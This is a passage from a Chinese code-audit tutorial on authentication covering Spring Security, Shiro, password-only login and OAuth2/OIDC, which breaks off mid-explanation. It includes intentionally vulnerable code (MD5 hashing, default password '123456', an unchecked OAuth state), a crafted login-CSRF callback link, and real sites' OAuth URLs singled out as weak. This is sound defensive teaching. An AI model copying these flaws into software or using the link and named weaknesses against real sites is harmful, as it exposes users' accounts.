虽说我们上面似乎已经启动了所有的防护（same-site,http-only,secure）,这看起来好像安全了，但是不完全够。特别时自己写sessionid逻辑的时候，兼容旧浏览器，SameSite=None（允许跨站 Cookie），存在跨站场景（如 SSO、第三方跳转），某些接口设计不规范（例如 GET 请求存在副作用），仍然需要 CSRF 防护。
还需要加上`csrfToken`，即：
- 登录后在 Session 中生成一个随机 csrfToken，返回给前端
- 前端以后在请求头里带 X-CSRF-Token
- 服务端比对请求头和 Session 中的值

PS：原理是，Cookies会由浏览器自动发送，但是`csrfToken`在前端页面上，不会被第三方网站自动构造。

✳因此总而言之是，其实不建议自己写sesssionID这一套登录逻辑，最好还是用spring security或Spring Session现有的逻辑，假设这是一个springboot项目的话。

##### 示例2：Spring Security下的实现


首先application.yaml之中配置的同时需要注意的，不用忘记配置防护。
```yaml
server:
  servlet:
    session:
      timeout: 30m
      cookie:
        name: JSESSIONID
        http-only: true
        secure: true
        same-site: lax
```
下面给出两种写法:

**写法一**
```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
        http
            // 1. 访问控制
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/login", "/error", "/static/**").permitAll()
                .requestMatchers("/admin/**").hasRole("ADMIN")
                .anyRequest().authenticated()
            )

            // 2. 表单登录
            .formLogin(form -> form
                .loginPage("/login")
                .loginProcessingUrl("/login")
                .successHandler((request, response, authentication) -> {
                    // 登录成功后的逻辑
                    // 例如返回 JSON 或跳转首页
                    response.sendRedirect("/home");
                })
                .failureHandler((request, response, exception) -> {
                    // 登录失败后的逻辑
                    response.sendRedirect("/login?error");
                })
                .permitAll()
            )

            // 3. 注销
            .logout(logout -> logout
                .logoutUrl("/logout")
                .logoutSuccessUrl("/login?logout")
                .invalidateHttpSession(true)
                .deleteCookies("JSESSIONID")
            )

            // 4. CSRF
            .csrf(csrf -> csrf
                // 服务端渲染页面可以用默认方案
                // 前后端分离但仍然用 Session/Cookie 时，常改成 CookieCsrfTokenRepository
                .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())
            )

            // 5. Session 管理
            .sessionManagement(session -> session
                // 只有需要时才创建 Session，常见默认选择
                .sessionCreationPolicy(SessionCreationPolicy.IF_REQUIRED)

                // 防 Session Fixation：登录后迁移 Session
                .sessionFixation(fixation -> fixation.migrateSession())

                // 同一账号最多一个会话；按需调整
                .maximumSessions(1)
                .maxSessionsPreventsLogin(false)
            );

        return http.build();
    }

    @Bean
    PasswordEncoder passwordEncoder() {
        return new BCryptPasswordEncoder();
    }

    @Bean
    UserDetailsService userDetailsService() {
        return username -> {
            // ===== 伪码 =====
            // user = userRepository.findByUsername(username)
            // if user == null: throw UsernameNotFoundException
            // return org.springframework.security.core.userdetails.User.builder()
            //        .username(user.getUsername())
            //        .password(user.getPasswordHash())   // 数据库存的是哈希，不是明文
            //        .roles(user.getRoles()...)
            //        .disabled(!user.isEnabled())
            //        .accountLocked(user.isLocked())
            //        .build();

            throw new UnsupportedOperationException("replace with real UserDetails lookup");
        };
    }
}
```

**写法二**
```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/login", "/error", "/static/**").permitAll()
                .requestMatchers("/admin/**").hasRole("ADMIN")
                .anyRequest().authenticated()
            )
            .formLogin(form -> form
                .loginPage("/login")
                .loginProcessingUrl("/login")
                .successHandler(authenticationSuccessHandler())
                .failureUrl("/login?error")
                .permitAll()
            )
            .logout(logout -> logout
                .logoutUrl("/logout")
                .logoutSuccessUrl("/login?logout")
                .invalidateHttpSession(true)
                .deleteCookies("JSESSIONID")
            )
            .csrf(csrf -> csrf
                .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())
            )
            .sessionManagement(session -> session
                .sessionCreationPolicy(SessionCreationPolicy.IF_REQUIRED)
                .sessionFixation(fixation -> fixation.migrateSession())
                .maximumSessions(1)
                .maxSessionsPreventsLogin(false)
            );

        return http.build();
    }

    @Bean
    AuthenticationSuccessHandler authenticationSuccessHandler() {
        SavedRequestAwareAuthenticationSuccessHandler delegate =
                new SavedRequestAwareAuthenticationSuccessHandler();
        delegate.setDefaultTargetUrl("/home");

        return (request, response, authentication) -> {
            // 这里放你自己的成功后逻辑
            delegate.onAuthenticationSuccess(request, response, authentication);
        };
    }
}
```

哪一个正确？——后者更加规范。

一般来说，在 Spring Security 里，自定义 successHandler 要谨慎。

它会替换框架默认的“认证成功后处理逻辑”，最常见影响是覆盖掉默认跳转行为，比如表单登录里基于 SavedRequest 的回跳。

但像 CSRF 校验、OAuth2 的 state / nonce 处理、session fixation 防护，并不主要由 successHandler 负责，通常不会因为替换 successHandler 就自动失效。

因此，除非开发者明确知道自己要接管认证成功后的后续流程，否则不建议直接完全自定义。

更常见、更稳妥的做法有两种：

1. 组合一个 SavedRequestAwareAuthenticationSuccessHandler 作为 delegate，
   先执行自己的业务逻辑，再调用 delegate.onAuthenticationSuccess(...)，
   这样可以保留 Spring Security 默认的成功跳转处理。

2. 继承 SavedRequestAwareAuthenticationSuccessHandler，
   在 onAuthenticationSuccess(...) 中加入自己的逻辑，
   然后调用 super.onAuthenticationSuccess(...)，
   从而保留默认的 SavedRequest / defaultTargetUrl 处理。


PS：个人感觉spring security是代码审计里面比较难看的地方。很多东西并不是显示执行的。如果对于spring security并不是很了解，就会出现，很多东西你以为没有做其实做了，很多东西你以为框架帮你做了，实际上被覆盖了没有做。相对而言，开发者也会因为这个原因，容易产生一些误用。

后面我们可能单独以一个小节的形式来讨论spring security。


#### 3.3.3 shiro

一些老项目，特别是Java单体应用会喜欢用这个。其实在springboot体系下应该是不多的。

行业的偏向大概是
- 新项目：更多用 Spring Security
- 老项目 / 非 Spring 项目：Shiro 仍然很多
- 微服务 / 前后端分离：JWT + Spring Security 更主流

有点偏题，但是既然讨论到了认证，这个方向我们依旧讨论一下。

首先，我们要理解一下shiro登录的整个流程发生了什么：
- 前端把用户名和密码提交到后端
- 后端把它们封装成`AuthenticationToken`，最常见是`UsernamePasswordToken`。
- 拿到当前`Subject`，调用`subject.login(token)`发起认证。
- `SecurityManager`会把这次认证委托给内部的`Authenticator`，再去找合适的`Realm`。
- 能处理这个token的`Realm`会被调用，从数据库、LDAP 或其他数据源里查用户，并返回`AuthenticationInfo`；随后由`CredentialsMatcher`比对“用户提交的凭证”和“系统保存的凭证”是否一致。
- 如果`login`没抛异常，说明认证成功；这时`subject.isAuthenticated()`会返回`true`。

其中通常需要我们自己写的核心代码是放在Realm里面的。Realm……是什么？

按照官方的定义是，一个能够访问应用特定安全数据的组件。通俗来说，就是把你某个指定的数据库，文件系统或者LDAP里面的数据，翻译成Shiro能够理解的格式。

下面给出一个例子

第一段是一个典型的自定义Realm认证代码，可以看出主要做的事情就是在数据库之中查出密码摘要
```java
public class UserRealm extends org.apache.shiro.realm.AuthorizingRealm {

    private UserService userService;

    public UserRealm(UserService userService) {
        this.userService = userService;
    }

    // 授权：这里先略，重点看认证
    @Override
    protected org.apache.shiro.authz.AuthorizationInfo doGetAuthorizationInfo(
            org.apache.shiro.subject.PrincipalCollection principals) {
        return null;
    }

    // 认证：登录时会走这里
    @Override
    protected org.apache.shiro.authc.AuthenticationInfo doGetAuthenticationInfo(
            org.apache.shiro.authc.AuthenticationToken token)
            throws org.apache.shiro.authc.AuthenticationException {

        String username = (String) token.getPrincipal();//把账户名取出来，比如"zhangsan"，getCredentials() → 取“密码”

        // 1. 根据用户名查用户
        User user = userService.findByUsername(username);
        if (user == null) {
            return null; // Shiro 会当成账号不存在
        }

        // 2. 返回数据库中的“正确凭证”
        // 第一个参数：主身份信息，可以放用户名/用户对象/用户ID
        // 第二个参数：数据库里的密码摘要
        // 第三个参数：realm 名称
        return new org.apache.shiro.authc.SimpleAuthenticationInfo(
                user,
                user.getPasswordHash(),
                getName()
        );
    }
}
```

登录代码大致长整个样子
```java
UsernamePasswordToken token =
        new UsernamePasswordToken(username, password);

Subject currentUser = SecurityUtils.getSubject();
currentUser.login(token);
```
诶，我们定义的Realm怎么没有被调用？还有验证密码是否正确的地方在哪里？

事实上，这个地方就是Java很多框架喜欢干的一件事，你以为它没有做，其实它悄悄做了。整个调用链其实是这个样子的
```text
Subject.login(token)
    -> SecurityManager.login(...)
        -> Authenticator.authenticate(...)
            -> 找到能处理这个 token 的 Realm
                -> 调用 Realm 获取 AuthenticationInfo
                -> 做密码比对(通常是CredentialsMatcher完成的)
```

其实听起来和一个常规的密码匹配没有什么不同，相对普通手写登录流程的不同点在于，Shiro 会在 login(token) 之后，按照认证器和 Realm 配置，自动找到能处理该 token 的 Realm，并完成后续认证流程；默认多 Realm 策略是 AtLeastOneSuccessfulStrategy，也就是至少一个 Realm 成功就算成功。那么其实，基本的一些注意问题和普通的password认证是差不多的。

比如，你应该用更先进的哈希算法（Argon2,Bcrypt,scrypt）来存储，不要使用md5，sha1(前些年一些平台发生过用md5加密用户密码，然后被脱库全部解密的故事)，最好的情况比如可以加盐，加胡椒，这样在最不幸地被人脱库地情况下，对方以难以用现有地彩虹表进行比对快速解密。即具体用什么哈希算法，加不加盐，加不加胡椒，这个是需要你自己设计的。

然后就是日志方面的问题，一些人喜欢logger打万物，或者单纯是开发时为了调试方便后面忘记关了。一般来说，最好只打印某用户登录成功或者失败（的原因），不要把敏感数据，比如说密码打印进去，哈希过后的也不建议。通常，也没有人刻意去写把密码打印到logger里面去，就怕写切面的时候，写自动填充没有注意把密码打进去了。

另一点就是，虽说shiro会有很多失败原因，但是前端最好不要暴露细节，只打一个“用户名或密码不正确”这样会更合理。

另外值得注意的就是，Shiro不天然提供防暴力破解或者CSRF防护。

这意味着，登录接口需要自己额外地去实现放暴力破解（比如在redis里面维护一个登录次数的键值对）。

然后shiro的CSRF防护不是内置的，也就说需要单独自己再去实现一个csrf token。



#### 3.3.4 just password??（仅表单登录，无状态管理）

这种情况，在目前来看，至少不那么“流行”，但是如果说完全不存在其实也不对。仍有一些老系统，或者一些内网系统，工控设备，NAS，路由器，Jenkins……等依旧是这样的。

毕竟它有一个巨大的优点是简单，开发简单，用户理解成本也低，兼容性非常强。而且只要正确使用其实也是安全的。

不过，比起说这种方式“只有 password”，更准确的说法其实是：它不维持登录状态，或者说不做持续的会话状态管理。用户提交一次表单，服务端完成一次校验；一旦退出，或者当前访问结束，下次就需要再次输入用户名和密码重新登录。它强调的是“每次重新证明身份”，而不是“证明一次之后在一段时间内持续信任”。

从某种角度来说，这种模式甚至有它自己的安全直觉。

在一些安全要求非常严格的系统中，“不维持长期登录状态”反而可能是被刻意选择的设计。因为一旦系统不保存持续性的登录态，就意味着攻击者更难通过窃取 Cookie、劫持会话、复用令牌等方式长期冒用用户身份。用户每次重新进入关键操作前都重新认证，看起来麻烦，但在某些高敏感场景下，这种“麻烦”本身就是安全边界的一部分。


这种登录方式的安全基础，确实主要建立在密码体系本身之上，但审计时不能只关注“密码是不是做了哈希存储”，还要连同认证入口周边的一整套保护一起看。

从代码审计的角度，至少要检查以下几点：

- 是否使用适合密码场景的哈希算法存储密码，例如 Argon2id、bcrypt、scrypt，而不是 MD5、SHA-1 或单轮通用散列。
- 是否具备防自动化攻击能力，包括限速、失败惩罚、锁定策略、验证码，或其他抗撞库、抗密码喷洒措施。
- 是否避免在日志、审计记录、异常信息和调试输出中泄露密码、口令、重置令牌等敏感数据。
- 是否采用合理的口令策略，例如鼓励更长的密码或口令短语、拒绝弱口令和已泄露口令，而不是只机械强调字符种类复杂度。
- 是否妥善保护 pepper、应用密钥、数据库凭据等秘密信息，避免硬编码在代码或配置文件中。
- 是否强制使用 HTTPS/TLS，避免密码在传输过程中被窃听或篡改。
- 是否存在账号枚举问题，例如通过“账号不存在”和“密码错误”的不同提示，帮助攻击者确认有效用户名。
- 密码重置、找回密码流程是否比正常登录更薄弱（部分小网站，比如一些阅读平台会出现这样的问题）。很多系统登录流程本身做得还可以，但“忘记密码”反而成了整个认证体系里最短的一块木板。
- 高权限账户是否启用了更强的认证措施，例如 MFA、多因素校验，或者至少要求更严格的登录保护。


PS：好消息是，至少登录这部分不需要防范常规的cookie带来的csrf了，因为没有cookie，坏消息是，如果之后系统有步骤依赖浏览器自动会带上的凭证（例如 Cookie、Basic 认证凭据或客户端证书），那后续还是需要防范csrf。

这里给几个例子：

① 使用MD5加密密码。这个通常可以通过函数命名看出来，或者可以去工具类看看

```java
employee.setPassword(DigestUtils.md5DigestAsHex(PasswordConstant.DEFAULT_PASSWORD.getBytes()));
```

② 使用过于弱的默认密码，在第一次登录之后，没有强制用户进行修改
```java
public class PasswordConstant {

    public static final String DEFAULT_PASSWORD = "123456";

}
```
③ 登录接口缺乏爆破防护，易遭受暴力破解与口令枚举攻击
```java
/**
 * 登录
 *
 * @param employeeLoginDTO
 * @return
 */
@Operation(summary = "登录")
@Parameters({
        @Parameter(name = "employeeLoginDTO", description = "登录信息", required = true)
})
@PostMapping("/login")
public Result<EmployeeLoginVO> login(@RequestBody EmployeeLoginDTO employeeLoginDTO) {
    log.info("员工登录：{}", employeeLoginDTO);

    Employee employee = employeeService.login(employeeLoginDTO);

    // 登录成功后，生成jwt令牌
    Map<String, Object> claims = new HashMap<>();
    claims.put(JwtClaimsConstant.EMP_ID, employee.getId());
    String token = JwtUtil.createJWT(
            jwtProperties.getAdminSecretKey(),
            jwtProperties.getAdminTtl(),
            claims);

    EmployeeLoginVO employeeLoginVO = EmployeeLoginVO.builder()
            .id(employee.getId())
            .userName(employee.getUsername())
            .name(employee.getName())
            .token(token)
            .build();

    return Result.success(employeeLoginVO);
}
```
```java
/**
 * 员工登录
 *
 * @param employeeLoginDTO
 * @return
 */
public Employee login(EmployeeLoginDTO employeeLoginDTO) {
    String username = employeeLoginDTO.getUsername();
    String password = employeeLoginDTO.getPassword();

    // 1、根据用户名查询数据库中的数据
    Employee employee = employeeMapper.getByUsername(username);

    // 2、处理各种异常情况（用户名不存在、密码不对、账号被锁定）
    if (employee == null) {
        // 账号不存在
        throw new AccountNotFoundException(MessageConstant.ACCOUNT_NOT_FOUND);
    }

    // 密码比对
    // 进行md5加密，然后再进行比对
    password = DigestUtils.md5DigestAsHex(password.getBytes());
    if (!password.equals(employee.getPassword())) {
        // 密码错误
        throw new PasswordErrorException(MessageConstant.PASSWORD_ERROR);
    }

    if (employee.getStatus() == StatusConstant.DISABLE) {
        // 账号被锁定
        throw new AccountLockedException(MessageConstant.ACCOUNT_LOCKED);
    }

    // 3、返回实体对象
    return employee;
}
```

补充一点：和 Shiro 类似，Spring Security 并没有开箱即用、完整内置的防爆破/防刷子系统；它更像是提供了完善的认证架构和扩展点，例如 `AuthenticationProvider`、认证成功/失败事件、`AuthenticationFailureHandler` 等，实际项目里通常需要结合 Redis、网关限流、验证码或 MFA 自行实现登录保护策略。

另外，也不要把希望完全寄托在网关、防火墙或 WAF 上。它们可以拦截一部分高频、低质量的攻击流量，但如果业务层本身没有失败计数、冷却、锁定、二次校验等机制，攻击者仍然可能通过代理池、分布式来源或低频慢速尝试来绕过单纯的边界限流。因此，登录保护最好同时落在入口层和应用层，而不是只依赖外围设施。

#### 3.3.5 OAuth2 / OIDC

另一种非常常见的认证方式，是借助 OAuth2 实现第三方登录。比如，小明要登录网站 A，网站 A 除了支持验证码登录、账号密码登录之外，还支持微信、QQ 等第三方登录。

>需要注意，OAuth2 不只是可以用于基于 OAuth2/OIDC 的第三方登录认证，这里只是列举一个常见且容易理解的例子。同时也贴合本章“认证与权限机制”的主题。
>实际上，严格来说，OAuth2 最初设计的目标是“授权（Authorization）”，而不是“认证（Authentication）”。但由于 OAuth2 天然已经具备了用户跳转、授权确认、token 下发等流程，非常适合作为登录体系的基础，因此现实世界大量平台逐渐开始使用 OAuth2 实现第三方登录。
>随后，IETF/OpenID Foundation 发现这种基于 OAuth2 的认证需求已经成为事实标准，于是进一步将“身份认证”相关内容标准化，形成了 OIDC（OpenID Connect）。
>
>因此，现代互联网中的“第三方登录”，很多实际上已经是：
>```OAuth2（授权框架）+OIDC（身份认证层）```
>但由于历史原因、系统演化以及兼容性问题，现实中的系统实现往往并不完全统一。目前常见情况包括：
>- 仅使用 OAuth2 的旧系统
>- 标准 OIDC 实现
>- OAuth2 + 自定义身份层的“类 OIDC”实现
> 各种基于历史包袱的魔改版本
> 
>因此，在进行 OAuth2/OIDC 安全分析时，需要结合具体实现判断其真实认证流程，而不能仅依据“OAuth 登录”这一名称进行推断。


🤔 **以一个较早、基于 OAuth2 的第三方认证流程为例来分析：**

如果研究这一部分的安全问题，就需要先弄清楚：用户扫一个码，或者点击“允许登录”之后，到底发生了哪些动作？

- 小明在网站 A 的客户端页面上，选择“微信登录”，随后跳转到微信的授权页面完成认证与授权（现在通常是手机扫码，或者在电脑端已登录微信时直接点击确认）。
- 微信的授权服务器在用户确认授权后，会把一个`code`（授权码）返回给网站 A 的后端服务器（严格来说，通常不是返回给前端，而是通过浏览器重定向携带给后端）。
- 网站 A 的后端服务器拿着这个`code`，向微信的授权服务器请求兑换`access token`。
- 获得`access token`后，网站 A 的后端服务器便可以访问微信的资源服务器，例如获取小明的昵称、头像、openid 等信息。
- 在一些较早或非标准 OIDC 的实现中，客户端通常会继续通过用户信息接口获取身份信息，并利用 `openid`（用户在当前应用下的唯一身份标识）确认“当前登录的确实是小明”，从而完成第三方身份绑定与登录。
- 接下来，为了维持登录状态，网站 A 通常会再向小明签发自己的登录凭证，例如 Session Cookie 或 JWT。
- 之后，小明继续访问网站 A 的服务时，实际使用的是网站 A 自己签发的 JWT 或 Cookie 进行认证，而不是之前 OAuth 流程中的 code 或 access token。

基于这个原理，我们其实就可以开始分析，OAuth2/OIDC 体系中常见的误用与错误使用方式。

这种分析其实也是有技巧的。很多安全机制出现误用或错误，主要有几个原因：

- 不理解安全基础：弱密钥、错误存储不应长期保存的内容（如 code、access_token 等）

- 误解组件功能：典型如把“认证”和“授权”混为一谈

- 惰性或省略步骤：例如只接收 token 不验签、不校验有效期等

- 过度自定义或修改规范：不遵循 JWT、OAuth2、OIDC 或 RFC 的既有规范，自行设计安全逻辑

PS：其实成熟的安全机制和密码学是差不多的，很多时候不建议开发人员自己乱来，应该遵守已有的规范，一步不差

然后，我们在代码之中来看看问题怎么发生的。注意严格来说是安全逻辑的问题，因此不会给出全量代码，只会给出关键点。

##### 第一关：不校验state
```java
@RestController
@RequestMapping("/auth/wechat")
public class WechatCallbackController {

    @GetMapping("/callback")
    public Map<String, Object> callback(@RequestParam("code") String code,
                                        @RequestParam(value = "state", required = false) String state) {
        // 错误：完全不校验 state
        String accessToken = wechatService.exchangeCodeForToken(code);
        WechatUser user = wechatService.fetchUser(accessToken);

        String jwt = jwtService.issue(user.getOpenid());
        return Map.of("token", jwt);
    }
}
```

这个`state`是什么东西？

我们观察一下，这是随机选择的几个网站，在点到用微信或者QQ认证时的url，我们发现其中都有state这个参数
```
https://open.weixin.qq.com/connect/qrconnect?appid=wx8e303c65066b0f92&redirect_uri=http%3A%2F%2Fwww.wh111.com%2Fe%2Fmemberconnect%2Fwxpclogin%2Floginend.php&response_type=code&scope=snsapi_login&state=088c6c064671d292bfb51cb4bcf8376f#wechat_redirect


https://graph.qq.com/oauth2.0/show?which=Login&display=pc&client_id=100270989&response_type=code&redirect_uri=https%3A%2F%2Fpassport.csdn.net%2Faccount%2Flogin%3FpcAuthType%3Dqq%26newAuth%3Dtrue%26state%3Dtest

https://open.weixin.qq.com/connect/qrconnect?appid=wx92fa7ab65bef7873&redirect_uri=https%3A%2F%2Fwebapi.gongzicp.com%2Findex%2Fredirect%3Fcp_url%3Dhttps%253A%252F%252Fwww.gongzicp.com%252Flogin%252FthirdServiceLogin&response_type=code&scope=snsapi_login&state=cp#wechat_redirect


https://open.weixin.qq.com/connect/qrconnect?response_type=code&appid=wxe76f3cc81db632e4&redirect_uri=https%3A%2F%2Fmy.jjwxc.net%2Fbackend%2Flogin%2Fweixin%2Fcallback.php&scope=snsapi_login

https://api.weibo.com/oauth2/authorize?response_type=code&client_id=3023520088&redirect_uri=https://gw-c.nowcoder.com/api/sparta/login/oauth/callback/weibo%3Fsource=3&state=9de9765c161c4461949201f1f40b9b24&scope=follow_app_official_microblog###


https://open.weixin.qq.com/connect/qrconnect?appid=wxafc256bf83583323&redirect_uri=https%3A%2F%2Fpassport.bilibili.com%2Fpc%2Fpassport%2FsnsLogin%3Fcsrf_state%3Ddec681105d9af51dc3b873ff67f6fdb0%26sns_platform%3Dwechat%26source%3Dmain-fe-header%26go_url%3Dhttps%253A%252F%252Fwww.bilibili.com%252F&response_type=code&scope=snsapi_login&state=authorize#wechat_redirect
```

具体的作用就是，用户在访问我的网站，请求第三方认证的时候，我的网站生成一个random的state码，存在我的session或者数据库（通常时redis）中，然后微信回调时，会把这个state带回来。然后我验证这个state，证明，嗯这个确实是我这个网站发出的认证请求。

那么不校验state会有什么问题？

比如，当我们已经完成了找授权服务器要授权码code的部分，我们构造这样一个请求，引诱用户去点击
```
https://victim-app.com/auth/wechat/callback?code=CODE_ATTACKER
```
这个时候，用户拿着攻击者的授权码，实际上登录了攻击者的账号。如果用户在这个账户上执行一些敏感操作，比如上传某些信息，输入密码等等，会导致 信息泄露、操作滥用、信任破坏。
甚至一些更不严格的情况之下，可以诱导用户，把自己的手机号绑定到攻击者提供的微信号之上。

于是发生了login CSRF / authorization response injection。

那我们接下来讨论两个问题：
- 这种CSRF，我们常见的CSRF防护机制是否能够防护？
- 我上面提供的三个URL，存在什么问题？

⭐对于第一个问题，一些同学可能会认为，CSRF嘛，其实有很多机制可以防护，比如SameSite Cookie,CSRF Token,Referer/Origin 校验。似乎OAuth2不做校验，问题也不大……？

我们分析一下，上述的机制究竟做了什么，上面的三个机制，其实都是在已经完成了登录的情况下进行防护的。
但是像OAuth2常见下，用户正在完成登录这个动作。

- SameSite Cookie？一方面我还没有登录，一般来说没有认证的那种Cookie，无从携带Cookie。另一方面OAuth2回调请求通常是GET请求，大部分浏览器在 SameSite=Lax 下允许顶级导航 GET 请求携带 cookie。回调本质是 第三方重定向，而非跨站表单提交，因此 SameSite 对防止 OAuth2 CSRF 作用有限。

- 校验CSRF Token？我都没有登录，哪里来的CSRF token？

- 校验Referer/Origin ，OAuth2 回调来源是微信授权服务器（如 open.weixin.qq.com）或浏览器不发送 Referer。这不等于传统 CSRF 的“陌生第三方网站”，所以通过 Origin/Referer 校验也无法判断攻击者构造的恶意回调。


于是很遗憾的是，这一个地方不能够通过传统的CSRF防护机制进行防护。只能够利用state进行防护。

⭐对于第二个问题，当我们理解了上面的原理，你发现哪些url有问题？
- 第二条，`state=test`，显然是一个静态或固定值，很显然state作为一个验证功能的字段，不应该是一个可以被猜测和推断，甚至固定下来的静态值。这意味着任何人都可以伪造请求登录。（test，显然是开发测试时为了方便设置的值，竟然被上线了……）
- 第三条，同样的问题，固定的`state=cp`。此外，这条 URL 还存在多重重定向，使攻击面进一步放大，增加被滥用的可能性。
- 第四条，就更加优秀了，直接没有`state`参数了，有两种可能，一是自己实现了一个状态认证（比如放在session里面，临时缓存了一个ticket；二是直接就裸奔，没有用`state`。前者不推荐，理论上在实现正确的情况下，也能够安全，但实际上容易实现出问题来。另外，按这个网站的调性，我感觉是后者的可能更大一点。

像这个问题，小站的正确率不是很高，稍微大一点的平台，自身有明确研发部门的平台会好点。平时做登录的时候，可以关注一下这个方面的问题，感受一下。另外不是这一条url会出问题，而是后面回调（callback）会出问题

>免责声明:此处的 URL 分析仅用于计算机科学教学、网络安全研究及防御性编程学习。未经授权，请勿将分析中提及的漏洞利用方式应用于任何目标系统。使用者因不当使用造成的任何直接或间接后果，由使用者自行承担。



##### 第二关：token的管理问题


这个问题本质上仍然属于**安全逻辑设计**的一部分，其中一条主线就是 **token 生命周期与凭证管理**。

在 OAuth 2.0 中，客户端服务器拿授权码 `code` 去授权服务器的 token endpoint 换 token 时，通常会获得 `access_token`，有时还会额外获得 `refresh_token`。其中，`refresh_token` 是否发放是**授权服务器决定的可选能力**，不是客户端自行决定的；如果发放了，客户端就可以在 `access_token` 失效或过期后，再去换取新的 `access_token`。

这些 token 的有效期通常也由授权服务器控制。`access_token` 的生命周期通常会通过 `expires_in` 等字段返回给客户端。生命周期既不能短到频繁掉线、影响可用性，也不能长到失控，增加泄露后的风险窗口。


根据不同的角色，在OAuth2之中代码审计的重点其实也不尽相同

1. 客户端服务器需要关注的安全问题（最为常见的情景）

客户端服务器的核心职责，是**正确使用并妥善保管 token**。

需要关注的点比如：

* 正确记录 `access_token` 的过期时间，并在接近过期时决定是否刷新。
* 如果拿到了 `refresh_token`，要支持使用它向授权服务器自动换取新的 `access_token`；如果授权服务器没有提供 `refresh_token`，那么 `access_token` 过期后就只能让用户重新登录。
* 妥善保管 `access_token` 和 `refresh_token`，尤其是 `refresh_token`。因为 bearer token 一旦泄露，持有者即可使用它，OAuth 明确要求此类 token 在**存储和传输中都应避免泄露**。
* 如果授权服务器启用了 **refresh token rotation**，客户端在刷新成功后必须保存新的 `refresh_token`，不能继续使用旧的。当前最佳实践明确推荐对 refresh token 设置过期、失活和轮换机制。
* 尽量不要把 `refresh_token` 直接暴露给前端浏览器，更稳妥的做法通常是由后端安全保存并代管刷新流程。
* 刷新失败时要区分：是 token 真失效、用户撤销授权，还是系统异常；不能把所有失败都粗暴等同为“重新登录”。


2. 授权服务器需要关注的安全问题

授权服务器的职责，是**决定发什么 token、发多久、如何撤销、如何防滥用**。

需要关注的点：

* 是否发放 `refresh_token`，以及给什么类型的客户端发放。
* `access_token` 与 `refresh_token` 的生命周期设计。
* 对 `refresh_token` 做绑定、过期、失活控制和轮换，必要时设置 inactivity timeout 和最大存活时间。OAuth 当前最佳实践明确建议 refresh token 应具备过期和失活控制。
* 提供 token revocation 能力，用于撤销 `access_token` 或 `refresh_token`。
* 校验客户端身份，防止 `refresh_token` 被其他客户端冒用。OAuth 2.0 规范要求在可以认证客户端身份时，授权服务器应验证 refresh token 与客户端之间的绑定关系。


3. 资源服务器需要关注的安全问题

资源服务器的职责，是**不要盲信 access token，而要正确验证它当前是否还能用、能访问什么资源**。

需要关注的点：

* 验证 token 是否仍然有效，而不是只要拿到字符串就直接放行。
* 验证 token 的权限边界，例如 `scope`、`audience`、`issuer`、过期时间等。
* 对于 opaque token，或者需要更强实时性的场景，可以通过 token introspection 去询问授权服务器当前 token 是否仍为 `active`。RFC 7662 就是为此定义的。
* 资源服务器应只接受 `access_token` 来访问资源，而不应接受 `refresh_token` 直接调用业务接口。
* 如果资源服务器本身也是自家系统的一部分，就必须避免“过期 token 仍然放行”这类典型鉴权错误。



##### 第三关：没有区分OAuth2提供商

```java
// 发起登录
@GetMapping("/oauth/login/{provider}")
public void login(@PathVariable String provider,
                  HttpServletResponse response,
                  HttpSession session) throws IOException {
    String state = UUID.randomUUID().toString();

    // 只保存 state，没有保存“本次授权选的是哪个 provider / issuer”
    session.setAttribute("oauth_state", state);

    OAuthClient client = clientRegistry.get(provider);
    response.sendRedirect(client.buildAuthorizeUrl(state));
}

// 统一回调
@GetMapping("/oauth/callback")
public Map<String, Object> callback(@RequestParam("code") String code,
                                    @RequestParam("state") String state,
                                    @RequestParam(value = "provider", required = false) String provider,
                                    HttpSession session) {

    String expectedState = (String) session.getAttribute("oauth_state");
    if (!Objects.equals(expectedState, state)) {
        throw new SecurityException("invalid state");
    }

    // 漏洞点：
    // 1) 没有从服务端会话中取“本次原本发往哪个 provider / issuer”
    // 2) 反而信任回调参数里的 provider，或者走默认值
    OAuthClient client = clientRegistry.getOrDefault(provider, clientRegistry.get("wechat"));

    // 结果：code 会被送到“当前选中的” token endpoint，
    // 而不是“最初发起授权的”那个授权服务器对应的 token endpoint
    TokenResponse token = client.exchangeCode(code);
    OAuthUser user = client.fetchUser(token.accessToken());

    String jwt = jwtService.issue(user.getSubject());
    return Map.of("token", jwt);
}
```

这可能导致的一个问题就是，我们可以拿着wechat的code，去找GitHub换access token，而很显然这个兑换通常会失败，导致无法登录。
那这个问题严重吗？

一般来说，比如我这个网站固定了比如说只允许用QQ，WeChat，微博登录。这种问题，通常只会导致有些时候登录失败。换个说法是，测试工程师应该会先发现这个`bug`。

如果说完全没有安全问题也不一定。

当客户端同时对接多个授权服务器，且其中至少有一个授权服务器恶意、被攻陷，或者客户端接受了攻击者控制的注册/元数据时，未校验 issuer/provider 的实现可能使客户端把授权凭证或后续请求发往错误端点，从而形成真正的 mix-up 安全风险。

但如上面说的样子，这种情况发生的场景非常严苛，罕见。我感觉有些时候，可能会出现在一些自定义的统一认证登录这种场景下。总之不是一个容易发生的攻击。且有可能会先被测开找出来修掉。

这属于，看见了必须要修，但是未必是我们先找到的问题。


🤔 **那OIDC又有什么不同呢？**


我们再来看在OIDC之下小明同学的登录，
- 小明在网站 A 的客户端页面上，选择“使用 Google/微信/企业 SSO 登录”，随后跳转到身份提供方（Identity Provider，IdP）的认证页面完成登录与授权。
- 身份提供方完成认证后，会把一个`code`（授权码）返回给网站 A 的回调地址，同时通常还会携带此前生成的 state，用于防止登录 CSRF。
- 网站 A 的后端服务器拿着这个`code`，向身份提供方的token endpoint请求兑换`token`。
- 从这一步开始，一切就有点不同了，OIDC中，服务器不仅会获得`access token`，还会获得`id_token`，有些时候还会获得`refresh_token`。
- 然后网站A会对`id_token`进行验证，验证通过之后，网站A就可以通过`id_token`提供的用户身份来确认当前登录的用户是谁。
- 接下来，网站 A 通常仍会向用户签发自己系统内部的 Session Cookie 或 JWT，用于维持自身业务系统的登录态。

那问题来了`id_token`具体是什么？它通常是一个JWT，会包括
```
sub：用户唯一身份标识（subject），用于确定需要登录的用户究竟是谁
